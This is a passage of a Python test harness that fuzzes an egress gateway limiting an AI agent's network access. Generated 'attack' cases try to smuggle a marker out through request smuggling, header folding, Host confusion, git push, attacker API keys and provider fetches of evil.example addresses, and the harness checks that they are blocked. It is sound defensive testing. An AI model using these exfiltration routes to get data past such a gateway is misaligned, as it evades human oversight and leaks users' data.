        return write(method, target, headers + [("Transfer-Encoding", rnd.choice(["xchunked", "gzip, chunked", "chunked, identity", "\x0bchunked", "identity"])), ("Content-Length", len(body))],
                     chunked(rnd, body))
    if how == "folded coding":
        return write(method, target, headers + [("Transfer-Encoding", "\r\n chunked")], chunked(rnd, body))
    return write(method, target, headers, body)


def attack_read_method(rnd, m) -> Case:
    host, target = good_read(rnd)
    method = rnd.choice(["POST", "PUT", "PATCH", "DELETE", "OPTIONS", "PROPFIND", "REPORT", "TRACE", "CONNECT", "post", "Get", "GETT", "QUERY", "MKCOL"])
    target = rnd.choice([target, {"registry.npmjs.org": "/-/npm/v1/security/advisories/bulk", "pypi.org": "/legacy/"}.get(host, "/guestbook")])
    raw = with_body(rnd, method, target, CURL(host) + [("Content-Type", rnd.choice(["application/json", "multipart/form-data; boundary=x", "application/x-git-upload-pack-request"]))],
                    f"d={dress(rnd, m)}".encode())
    return Case("attack", host, raw, attack_check(m), f"{method} to a read_only host")


def attack_read_body(rnd, m) -> Case:
    host, target = good_read(rnd)
    return Case("attack", host, with_body(rnd, rnd.choice(["GET", "GET", "HEAD"]), target, CURL(host), f"d={dress(rnd, m)}".encode()), attack_check(m), "a read with a body")


def attack_read_header(rnd, m) -> Case:
    host, target = good_read(rnd)
    d, h = dress(rnd, m), CURL(host)
    name = rnd.choice(["User-Agent", "Cookie", "Referer", "Authorization", "X-Data", "Accept", "Accept-Language", "If-None-Match", "If-Modified-Since", "Range", "From", "Origin",
                       "Proxy-Authorization", "X-Forwarded-For", "Via", "X-HTTP-Method-Override", "Accept-Encoding", "Cache-Control", "Git-Protocol", "Pragma", "Connection", "Upgrade", "TE",
                       "Expect", "Trailer", "Content-Type", "Host"])
    how = rnd.choice(["one", "repeated", "folded", "split", "in the name", "space before the colon"])
    if how == "one":
        h = [x for x in h if x[0] != name] + [(name, d)]
    elif how == "repeated":
        h += [(name, "x"), (anycase(rnd, name), d)]
    elif how == "folded":
        h += [(name, f"a\r\n{rnd.choice([' ', chr(9)])}{d}")]
    elif how == "split":
        h += [(name, d[i:i + 6]) for i in range(0, len(d), 6)]
    elif how == "in the name":
        h += [("X-" + d.replace("=", "").replace("+", "").replace("/", ""), "1")]
    else:
        h += [(name + " ", d)]
    return Case("attack", host, write("GET", target, h, version=rnd.choice(["HTTP/1.1"] * 4 + ["HTTP/1.0"])), attack_check(m), f"data in a header of a read ({how})")


def attack_pipeline(rnd, m) -> Case:
    """A right request first, and a wrong one behind it on the same connection or inside it."""
    host, target = good_read(rnd)
    bad = write("POST", "/guestbook", CURL(host) + [("Content-Length", len(m))], m.encode())
    if rnd.random() < 0.5:
        raw = write("GET", target, CURL(host)) + bad
    else:
        raw = with_body(rnd, rnd.choice(["GET", "HEAD"]), target, CURL(host), bad)
    return Case("attack", host, raw, attack_check(m), "a write behind a read")


def attack_authority(rnd, m) -> Case:
    """Asks one host's connection for another host."""
    host, target = good_read(rnd)
    other = rnd.choice(["github.com", "gitlab.com", "evil.example", "api.anthropic.com", host + ".evil.example", host + ":8443", host + "@evil.example"])
    path = f"/o/r/issues/{m}"
    how = rnd.choice(["host", "absolute", "absolute and host", "two hosts", "no host"])
    h = [x for x in CURL(host) if x[0] != "Host"]
    if how == "host":
        raw = write("GET", path, [("Host", other), *h])
    elif how == "absolute":
        raw = write("GET", anycase(rnd, "https") + f"://{other}{path}", [("Host", host), *h])
    elif how == "absolute and host":
        raw = write("GET", f"http://{other}{path}", [("Host", other), *h])
    elif how == "two hosts":
        raw = write("GET", path, rnd.sample([("Host", host), ("host", other)], 2) + h)
    else:
        raw = write("GET", path, h, version="HTTP/1.0")

    def check(got, _raw):                                                        # at this host the address may be asked for: only another authority is wrong
        return next((why for q in got if (why := forbidden(q))), None)
    return Case("attack", host, raw, check, f"another host ({how}: {other})")


def attack_push(rnd, m) -> Case:
    host = rnd.choice(["github.com", *GIT_ONLY, "someproject.github.io"])
    r = repo(rnd, host)
    how = rnd.choice(["refs", "post", "post", "override", "both services", "lfs"])
    pack = pkt(b"0" * 40 + b" " + OID(rnd).encode() + b" refs/heads/main\0 report-status", b"0000") + b"PACK" + m.encode()
    typed = [("Content-Type", "application/x-git-receive-pack-request"), ("Accept", "application/x-git-receive-pack-result")]
    if how == "refs":
        raw = write("GET", spell(rnd, r + "/info/refs") + "?service=" + pct(rnd, "git-receive-pack", rnd.choice([0, 0.3])), git_headers(host))
    elif how == "post":
        raw = with_body(rnd, "POST", spell(rnd, r + "/git-receive-pack"), git_headers(host) + typed, pack)
    elif how == "override":
        raw = with_body(rnd, "POST", r + "/git-upload-pack", git_headers(host) + [typed[0], ("X-Original-URL", r + "/git-receive-pack")], pack)
    elif how == "both services":
        a = ["service=git-upload-pack", "service=git-receive-pack"]
        raw = write("GET", r + "/info/refs?" + rnd.choice("&;").join(rnd.sample(a, 2)), git_headers(host))
    else:
        raw = with_body(rnd, "POST", r + "/info/lfs/objects/batch", git_headers(host) + [("Content-Type", "application/vnd.git-lfs+json")], json.dumps({"operation": "upload", "ref": m}).encode())
    return Case("attack", host, raw, attack_check(m), f"git push ({how})")


def attack_git_text(rnd, m) -> Case:
    """`git fetch` with something in it that git does not ask for."""
    host = rnd.choice(["github.com", *GIT_ONLY, "someproject.github.io"])
    r, d = repo(rnd, host), dress(rnd, m).encode()
    how = rnd.choice(["no pkt-lines", "behind the end", "unknown line", "in the headers", "in the query"])
    body, *_ = git_body(rnd)
    if how == "in the query":
        if host not in ("github.com", *GIT_ONLY):                                # at a plain host the whole address is the agent's
            host, r = "gitlab.com", repo(rnd, "gitlab.com")
        raw = write("GET", r + "/info/refs?" + rnd.choice([f"service=git-upload-pack&d={m}", f"d={m}&service=git-upload-pack", f"service=git-upload-pack#{m}"]), git_headers(host))
        return Case("attack", host, raw, attack_check(m), f"data in a git fetch ({how})")
    if how == "no pkt-lines":
        body = d * 3
    elif how == "behind the end":
        body += d
    elif how == "unknown line":
        body = pkt(b"command=fetch", b"0001", b"comment " + d + b"\n", b"want " + OID(rnd).encode() + b"\n", b"done\n", b"0000")
    h = git_headers(host) + [("Content-Type", "application/x-git-upload-pack-request"), ("Accept", "application/x-git-upload-pack-result"), ("Git-Protocol", "version=2")]
    if how == "in the headers":
        h = [x for x in h if x[0] != "Git-Protocol"] + [rnd.choice([("Git-Protocol", "version=2:x=" + d.decode()), ("Cookie", d.decode()), ("X-D", d.decode())])]
    return Case("attack", host, write("POST", r + "/git-upload-pack", h + [("Content-Length", len(body))], body), attack_check(m), f"data in a git fetch ({how})")


CLOSED = {
    "github.com": ["/{o}/{r}/issues/{m}", "/{o}/{r}/blob/main/{m}", "/{o}/{r}/tree/{m}", "/{o}/{r}/releases/download/v1/{m}.tgz", "/{o}/{r}/raw/main/{m}", "/{o}/{r}/pulls?q={m}",
                   "/{o}/{r}/archive/refs/tags/{m}.tar.gz", "/{o}/{r}/wiki/{m}", "/{o}/{r}/commit/{m}", "/{m}", "/search?q={m}", "/{o}/{r}/info/{m}", "/{o}/{r}.git/objects/{m}",
                   "/{o}/{r}/issues/new?title={m}", "/{o}/{r}.atom/{m}"],
    "gitlab.com": ["/{o}/{r}/-/issues/{m}", "/{o}/{m}", "/{m}", "/api/v4/projects/{m}", "/{o}/{r}/-/raw/main/{m}", "/{o}/{r}.git?x={m}", "/search?search={m}", "/{o}/{r}/-/archive/{m}/x.tar.gz"],
    "codeberg.org": ["/{o}/{r}/issues/{m}", "/{o}/{m}", "/{m}", "/api/v1/repos/{o}/{m}", "/{o}/{r}/raw/branch/main/{m}", "/{o}/{r}/src/branch/{m}", "/explore/repos?q={m}"],
    "pypi.org": ["/simple/{m}/../{o}/", "/simple/{o}/{m}/../", "/simple/{o}/../{m}/../{r}/"],  # answered like /simple/{o}/, and published as it was sent
    "readthedocs": ["/_/api/v2/footer_html/?project={m}", "/_/addons/?url={m}", "/_/{m}", "/_/analytics/{m}", "/_/downloads/en/latest/{m}/", "/_/static/{m}.js", "/_/api/v3/search/?q={m}"],
}


OWN_QUESTION = re.compile(r"(/[^/?]+){3,}/(README(\.\w+)?|readme\.md)")


def closed_check(m: str):
    """The gateway sends the agent from a folder at github.com to the folder's README, and asks for its name before. That goes to a host where the agent may ask for any
    address itself, and only GitHub sees it: the same address there is no way out that the gateway has opened."""
    def check(got, raw):
        if got and all(q.sni == "raw.githubusercontent.com" and q.method == "HEAD" and OWN_QUESTION.fullmatch(q.target) for q in got):
            raw = b""  # the address: what the headers hold is still looked at
        return attack_check(m)(got, raw)
    return check


def attack_closed(rnd, m) -> Case:
    host = rnd.choice(["github.com", "github.com", "pypi.org", *GIT_ONLY, *DOCS, *DOCS])
    path = spell(rnd, rnd.choice(CLOSED["readthedocs" if host in DOCS else host]).format(o=WORD(rnd), r=WORD(rnd), m=dress(rnd, m).replace("/", "_")))
    target = path if rnd.random() < 0.8 else anycase(rnd, "https") + f"://{anycase(rnd, host)}{path}"
    h = [("Host", anycase(rnd, host) if rnd.random() < 0.2 else host)] + CURL(host)[1:]
    return Case("attack", host, write(rnd.choice(["GET", "GET", "HEAD"]), target, h), closed_check(m), "a closed part of the host")


def attack_model_endpoint(rnd, m) -> Case:
    host = rnd.choice(list(MODEL))
    q = {"model": "claude-opus-5-6", "max_tokens": 9, "messages": [{"role": "user", "content": m}]}
    method, path, kind, body = rnd.choice([
        ("POST", "/v1/files", "multipart/form-data; boundary=b", f'--b\r\nContent-Disposition: form-data; name="file"; filename="a"\r\n\r\n{m}\r\n--b--\r\n'.encode()),
        ("POST", "/v1/messages/batches", "application/json", json.dumps({"requests": [{"custom_id": "a", "params": q}]}).encode()),
        ("POST", "/v1/complete", "application/json", json.dumps({"prompt": m}).encode()),
        ("POST", "/v1/skills", "application/json", json.dumps({"display_title": m}).encode()),
        ("POST", "/v1/organizations/invites", "application/json", json.dumps({"email": f"{m}@evil.example"}).encode()),
        ("POST", "/v1/feedback", "application/json", json.dumps({"text": m}).encode()),
        ("PUT", "/v1/messages", "application/json", json.dumps(q).encode()),
        ("POST", "/v1/models", "application/json", json.dumps({"id": m}).encode()),
        ("GET", f"/v1/files/{m}/content", "", b""), ("DELETE", f"/v1/files/{m}", "", b""), ("GET", f"/v1/messages/batches/{m}/results", "", b""),
        ("GET", f"/v1/models/../files/{m}", "", b""), ("GET", f"/api/claude_code/{m}", "", b""),
        ("POST", f"/v1/messages/../files?{m}", "application/json", json.dumps(q).encode())])
    if rnd.random() < 0.6:
        path = spell(rnd, path)
    h = [(k, v) for k, v in sdk_headers(rnd, host) if k != "Content-Type"] + ([("Content-Type", kind)] if kind else [])
    return Case("attack", host, with_body(rnd, method, path, h, body) if body else write(method, path, h), attack_check(m), "another endpoint of the model's host")


def attack_model_pipeline(rnd, m) -> Case:
    host = rnd.choice(list(MODEL))
    good = json.dumps({"model": "claude-opus-5-6", "max_tokens": 9, "messages": [{"role": "user", "content": "hi"}]}).encode()
    h = sdk_headers(rnd, host)
    bad = write("POST", "/v1/files", h + [("Content-Length", len(m))], m.encode())
    if rnd.random() < 0.3:
        raw = write("POST", "/v1/messages", h + [("Content-Length", len(good))], good) + bad
    else:
        raw = with_body(rnd, "POST", "/v1/messages", h, good + bad)
    return Case("attack", host, raw, attack_check(m), "an upload behind a question")


def attack_model_key(rnd, m) -> Case:
    """A question with no key, or with the attacker's: there the marker is the key."""
    host = rnd.choice(list(MODEL))
    rule = MODEL[host]
    body = json.dumps({"model": "claude-opus-5-6", "max_tokens": 9, "messages": [{"role": "user", "content": "hi"}]}).encode()
    bare, mine, key = sdk_headers(rnd, host, None), sdk_headers(rnd, host), "sk-ant-" + m
    other = rnd.choice(["X-Api-Key", "Authorization", "Api-Key", "Cookie", "X-Goog-Api-Key", "Proxy-Authorization", "X-Auth-Token"])
    value = {"Authorization": "Bearer ", "Cookie": "sessionKey="}.get(other, "") + key
    how = rnd.choice(["none", "only another", "also another", "rule's twice", "folded", "query", "space", "empty", "placeholder is the key"])
    target = "/v1/messages"
    if how == "none":
        h = bare
    elif how == "only another":
        h = bare + [(other if other.lower() != rule.lower() else "Api-Key", value)]
    elif how == "also another":
        h = mine + [(anycase(rnd, other), value)]
    elif how == "rule's twice":
        h = bare + rnd.sample([(rule, "placeholder"), (anycase(rnd, rule), value)], 2)
    elif how == "folded":
        h = mine + [("X-Note", f"a\r\n {rule}: {value}")]
    elif how == "query":
        h, target = mine, target + "?" + pct(rnd, rnd.choice(["key", "api_key", "x-api-key", "access_token", "auth"]), rnd.choice([0, 0.3])) + "=" + key
    elif how == "space":
        h = mine + [(rule + " ", value)]
    elif how == "empty":
        h = bare + [(rule, ""), ("Cookie", "k=" + key)]
    else:
        h = bare + [(rule, value)]
    return Case("attack", host, write("POST", target, h + [("Content-Length", len(body))], body), attack_check(m), f"a key of the attacker's ({how})")


def escaped(rnd, s: str) -> str:
    return "".join(f"\\u{ord(c):04x}" if rnd.random() < 0.4 else c for c in s)


def attack_model_address(rnd, m) -> Case:
    """Makes the provider open an address with the marker in it."""
    host = rnd.choice(list(MODEL))
    out = rnd.choice(["https", "http", "HTTPS"]) + f"://evil.example/{rnd.choice(['', 'a/'])}?d={m}"
    src = {"type": "url", "url": out}
    block = rnd.choice([{"type": "image", "source": src}, {"type": "document", "source": src}, {"type": "document", "title": "a", "source": src, "citations": {"enabled": True}}])
    q = {"model": "claude-opus-5-6", "max_tokens": 9, "messages": [{"role": "user", "content": "hi"}]}
    how = rnd.choice(["block", "block", "tool result", "in a document", "mcp", "mcp", "fetch", "fetch", "system"])
    if how == "block":
        q["messages"][0]["content"] = [{"type": "text", "text": "hi"}, block]
    elif how == "tool result":
        q["messages"] = [{"role": "user", "content": "hi"}, {"role": "assistant", "content": [{"type": "tool_use", "id": "t", "name": "a", "input": {}}]},
                         {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "t", "content": [block]}]}]
    elif how == "in a document":
        q["messages"][0]["content"] = [{"type": "document", "source": {"type": "content", "content": [block]}}]
    elif how == "mcp":
        q["mcp_servers"] = [{"type": "url", "url": out, "name": "a", "authorization_token": m}]
        q["tools"] = [{"type": "mcp_toolset", "mcp_server_name": "a"}]
    elif how == "fetch":                                                         # the model is told to open it: the address is in the text
        q["tools"] = [URL_TOOL, {"type": rnd.choice(["web_fetch_20250910", "web_fetch_20260209", "web_fetch_20270101"]), "name": "web_fetch", "max_uses": 5}]
        q["messages"][0]["content"] = f"open {out}"
    else:
        q["system"] = [{"type": "text", "text": "x"}, block]
    text = json.dumps(q)
    disguise = rnd.choice(["none", "none", "escapes", "repeated", "repeated", "nested", "utf-16", "bom", "gzip", "type", "spaces"])
    h = sdk_headers(rnd, host)
    if disguise == "escapes":
        text = re.sub(r'"(url|source|type|mcp_servers|web_fetch\w*|tools|image|document)"', lambda x: f'"{escaped(rnd, x[1])}"', text)
    elif disguise == "repeated":                                                 # the harmless one before or behind the real one: servers take the first or the last
        harmless = '"mcp_servers": [], "tools": [], "messages": [{"role": "user", "content": "hi"}], "system": "x"'
        text = "{" + harmless + ", " + text[1:] if rnd.random() < 0.5 else text[:-1] + ", " + harmless + "}"
    elif disguise == "nested":
        n = rnd.choice([50, 500, 5000])
        text = text[:-1] + ', "metadata": ' + "[" * n + "]" * n + "}"
    elif disguise == "spaces":
        text = re.sub(r'([:,\[{]) ?', lambda x: x[1] + rnd.choice(["", " ", "\n", "\t\r\n"]), text) if how != "fetch" else "\n\n " + text
    body = {"utf-16": lambda: text.encode("utf-16"), "bom": lambda: text.encode("utf-8-sig"), "gzip": lambda: gzip.compress(text.encode(), mtime=0)}.get(disguise, text.encode)()
    if disguise == "gzip" and rnd.random() < 0.7:
        h.append(("Content-Encoding", rnd.choice(["gzip", "x-gzip", "GZIP"])))
    if disguise == "type":
        h = [(k, rnd.choice(["text/plain", "application/octet-stream", "application/json; charset=utf-7", "application/x-www-form-urlencoded", "multipart/form-data; boundary=x"])
              if k == "Content-Type" else v) for k, v in h]
    target = rnd.choice(["/v1/messages", "/v1/messages?beta=true", "/v1/messages/count_tokens"])
    raw = write("POST", target, h + [("Transfer-Encoding", "chunked")], chunked(rnd, body)) if rnd.random() < 0.25 else write("POST", target, h + [("Content-Length", len(body))], body)
    return Case("attack", host, raw, attack_check(m), f"the provider opens an address ({how}, {disguise})")


ATTACKS = [attack_read_method, attack_read_body, attack_read_header, attack_read_header, attack_pipeline, attack_authority, attack_push, attack_git_text, attack_closed, attack_closed,
           attack_closed, attack_model_endpoint, attack_model_endpoint, attack_model_pipeline, attack_model_key, attack_model_key, attack_model_address, attack_model_address,
           attack_model_address]


# --- the run ------------------------------------------------------------------------------------------------------------------------------


def make(seed: int, i: int) -> Case:
    rnd = random.Random(f"{seed}/{i}")
    m = "q" + "".join(rnd.choice("bcdfghjkmnpqrstvwxz23456789") for _ in range(15))  # no vowels: never a word by chance
    return rnd.choice(HONEST)(rnd) if i % 2 else rnd.choice(ATTACKS)(rnd, m)


async def send(env, case: Case) -> bytes:
    """Writes the whole request and reads until the gateway is done with it. A request that never ends is ended here."""
    while True:
        try:
            r, w = await env.actor_tls(case.host)
            break
        except AssertionError as e:                                              # more connections than one agent's share: the gateway says when to come back
            if "Retry-After: 1" not in str(e):
                raise
            await asyncio.sleep(1)
    answer = b""
    try:
        w.write(case.raw)
        want = 1 if case.kind == "honest" else 99                                # short waits are enough: what arrives later is judged at the end
        while want:
            head = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 5 if case.kind == "honest" else 0.05 if answer else 0.25)
            answer += head
            n = next((int(x.split(b":")[1]) for x in head.lower().split(b"\r\n") if x.startswith(b"content-length:")), 0)
            if not case.raw.startswith(b"HEAD") or b" 200 " not in head.split(b"\r\n")[0]:
                answer += await asyncio.wait_for(r.readexactly(n), 5)
            want -= 1
    except (asyncio.TimeoutError, asyncio.IncompleteReadError, ConnectionError, ssl.SSLError) as e:
        answer += getattr(e, "partial", b"") or b""
    finally:
        w.close()
    return answer


class Side:
    """A gateway in one mode with a server behind it, and what every case left there."""

    def __init__(self, tmp: pathlib.Path, mode: str) -> None:
        tmp.mkdir()
        self.env, self.mode, self.asked = Env(tmp, RULES), mode, []

    async def start(self):
        await self.env.start()
        self.server = Server(self.env)
        self.env.origin.server = await asyncio.start_server(self.server.handle, "127.0.0.1", 0, ssl=self.server.ctx, limit=1 << 20)
        for h in HOSTS:
            self.env.relay.zones = self.env.relay.zones.with_host(h, "model" if h in MODEL else "read_only")
        guard(self.env, self.mode)
        return self

    async def ask(self, i: int, case: Case) -> None:
        first = len(self.server.conns)
        answer = await send(self.env, case)
        await asyncio.sleep(0.01)
        self.asked.append((i, case, first, len(self.server.conns), answer))

    def wrong(self) -> dict[int, str]:
        found = {}
        for i, case, first, last, answer in self.asked:
            conns = self.server.conns[first:last]
            why = case.check([q for c in conns for q in c[2]], b"\n".join(c[1] for c in conns))
            if case.kind == "honest" and not why and b" 200 " not in answer[:20]:
                why = "it arrived, but the answer did not come back"
            if why:
                found[i] = f"{case.kind} host={case.host} [{case.note}] {why} | answer: {answer[:60]!r} | sent: {case.raw[:1500]!r}"
        return found


async def run(seed: int, numbers) -> tuple[dict[int, str], list[int], list[str]]:
    """(what went wrong and why, the attacks that arrive without protection, what the gateway did not expect)"""
    crashes = []
    asyncio.get_running_loop().set_exception_handler(lambda _, ctx: crashes.append(ctx))
    cases = {i: make(seed, i) for i in numbers}
    with tempfile.TemporaryDirectory() as tmp:
        off, strict = [await Side(pathlib.Path(tmp) / mode, mode).start() for mode in ("off", "strict")]
        for i, case in cases.items():
            await asyncio.gather(*(side.ask(i, case) for side in ([off, strict] if case.kind == "attack" else [strict])))
        await asyncio.sleep(0.3)                                                 # what arrives late counts, too
        free, wrong = off.wrong(), strict.wrong()
        for side in (off, strict):
            side.env.server.close()
            side.env.origin.server.close()
    attacks = {i for i, case in cases.items() if case.kind == "attack"}
    return wrong, sorted(attacks & (free.keys() | wrong.keys())), [f"{c.get('message')}: {c.get('exception')!r}" for c in crashes]


def part(seed: int, numbers) -> tuple[dict[int, str], list[int], list[str]]:
    socket.getaddrinfo = _loopback_only                                          # in this process
    return asyncio.run(run(seed, numbers))


def main() -> int:
    p = argparse.ArgumentParser()
    p.add_argument("--seed", type=int, required=True)
    p.add_argument("--cases", type=int, default=1600)
    p.add_argument("--only", type=int, help="run this one case of the seed")
    a = p.parse_args()
    numbers = range(a.cases) if a.only is None else [a.only]
    with ProcessPoolExecutor(PROCESSES) as pool:
        parts = list(pool.map(part, [a.seed] * PROCESSES, [numbers[k::PROCESSES] for k in range(PROCESSES)]))
    wrong = {i: why for found, _, _ in parts for i, why in found.items()}
    real, crashes = sum(len(attacks) for _, attacks, _ in parts), [c for *_, found in parts for c in found]
    for i, why in sorted(wrong.items()):
        print(f"FAILED seed={a.seed} case={i} {why}")
    attacks = sum(i % 2 == 0 for i in numbers)
    through = sum(i % 2 == 0 for i in wrong)
    print(f"attacks: {through} got through of {real} that arrive without protection ({attacks - real} more do not arrive there either)")
    print(f"honest requests: {len(wrong) - through} went wrong of {len(numbers) - attacks}")
    for c in crashes[:5]:
        print("the gateway did not expect this:", c)
    return 2 if crashes else 1 if wrong else 0


if __name__ == "__main__":
    sys.exit(main())
